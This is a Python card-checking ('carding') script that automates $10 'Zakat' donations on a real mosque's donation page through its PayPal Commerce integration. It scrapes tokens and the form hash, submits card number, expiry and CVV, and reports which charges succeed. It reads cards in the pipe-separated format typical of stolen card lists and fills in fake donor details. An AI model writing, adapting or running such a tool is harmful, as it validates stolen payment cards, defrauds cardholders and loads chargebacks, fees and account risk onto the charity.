import arequest, asyncio, re,base64, uuid
async def main(cc,mm,yy,cvv):
    if len(yy) == 2: yy = '20'+yy
    async with arequest.Session() as r:
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7','user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',}
        response = await r.get('https://campbellfieldmosque.org.au/why-donate/', headers=headers)
        ct = re.findall(r'data-client-token":"([^"]+)"', response.text)[0].strip(); at = base64.b64decode(ct).decode().split('"accessToken":"')[1].split('"')[0]; hash = re.findall(r'name="give-form-hash" value="([^"]+)"', response.text)[0].strip()
        headers = {'accept': '*/*','accept-language': 'en-US,en;q=0.9','cache-control': 'no-cache','origin': 'https://campbellfieldmosque.org.au','pragma': 'no-cache','priority': 'u=1, i','referer': 'https://campbellfieldmosque.org.au/why-donate/','sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"','user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',}
        params = {'action': 'give_paypal_commerce_create_order',}
        files = {
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, '1135-1'),
            'give-form-id': (None, '1135'),
            'give-form-title': (None, 'Zakat'),
            'give-current-url': (None, 'https://campbellfieldmosque.org.au/why-donate/'),
            'give-form-url': (None, 'https://campbellfieldmosque.org.au/why-donate/'),
            'give-form-minimum': (None, '10.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, hash),
            'give-price-id': (None, '0'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            'give_recurring_donation_details': (None, '{"is_recurring":false}'),
            'give-amount': (None, '10.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'Ayan'),
            'give_last': (None, 'Noob'),
            'give_email': (None, 'sadyougay@gmail.com'),
            'card_name': (None, 'Ayan'),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        }
        response = await r.post('https://campbellfieldmosque.org.au/wp-admin/admin-ajax.php',params=params,headers=headers,files=files); id = response.json()['data']['id']
        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'authorization': f'Bearer {at}',
            'braintree-sdk-version': '3.32.0-payments-sdk-dev',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'paypal-client-metadata-id': str(uuid.uuid4()),
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
        }

        json_data = {
            'payment_source': {
                'card': {
                    'number': cc,
                    'expiry': f'{yy}-{mm}',
                    'security_code': cvv,
                    'attributes': {
                        'verification': {
                            'method': 'SCA_WHEN_REQUIRED',
                        },
                    },
                },
            },
            'application_context': {
                'vault': False,
            },
        }

        response = await r.post(f'https://cors.api.paypal.com/v2/checkout/orders/{id}/confirm-payment-source',headers=headers,json=json_data)
        if response.status_code == 422:
            print('UNPROCESSABLE ENTITY')
            return
        headers = {'accept': '*/*','accept-language': 'en-US,en;q=0.9','cache-control': 'no-cache','content-type': 'multipart/form-data; boundary=----WebKitFormBoundaryNSbEYarBB3Ni6WM3','origin': 'https://campbellfieldmosque.org.au','referer': 'https://campbellfieldmosque.org.au/why-donate/','user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'}
        params = {'action': 'give_paypal_commerce_approve_order','order': id}
        files = {
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, '1135-1'),
            'give-form-id': (None, '1135'),
            'give-form-title': (None, 'Zakat'),
            'give-current-url': (None, 'https://campbellfieldmosque.org.au/why-donate/'),
            'give-form-url': (None, 'https://campbellfieldmosque.org.au/why-donate/'),
            'give-form-minimum': (None, '10.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, hash),
            'give-price-id': (None, '0'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            'give_recurring_donation_details': (None, '{"is_recurring":false}'),
            'give-amount': (None, '10.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'Ayan'),
            'give_last': (None, 'Noob'),
            'give_email': (None, 'sadyougay@gmail.com'),
            'card_name': (None, 'Ayan'),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        }
        response = await r.post(
            'https://campbellfieldmosque.org.au/wp-admin/admin-ajax.php',params=params,headers=headers,files=files)
        if response.json()['success'] == True: print('10$ Charged Successfully')
        print(response.json()['data']['error'])
            
if __name__ == '__main__':
    while True:
        card = input("Enter Card Number: ")
        cc, mm, yy, cvv = card.split('|')
        asyncio.run(main(cc,mm,yy,cvv))
        
    